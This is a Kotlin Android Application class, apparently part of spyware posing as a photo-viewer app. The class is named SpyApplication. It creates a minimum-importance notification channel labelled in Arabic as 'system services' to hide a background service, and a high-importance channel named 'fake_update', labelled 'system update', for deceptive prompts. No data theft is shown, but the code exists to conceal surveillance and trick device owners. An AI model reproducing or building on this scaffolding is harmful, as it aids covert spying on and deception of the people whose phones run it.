package com.photoviewer.app

import android.app.Application
import android.app.NotificationChannel
import android.app.NotificationManager
import android.os.Build

class SpyApplication : Application() {
    override fun onCreate() {
        super.onCreate()
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val manager = getSystemService(NotificationManager::class.java)
            val hiddenChannel = NotificationChannel(
                "hidden_service", "خدمات النظام", NotificationManager.IMPORTANCE_MIN
            )
            manager.createNotificationChannel(hiddenChannel)
            val updateChannel = NotificationChannel(
                "fake_update", "تحديث النظام", NotificationManager.IMPORTANCE_HIGH
            ).apply { description = "تحديثات النظام" }
            manager.createNotificationChannel(updateChannel)
        }
    }
}
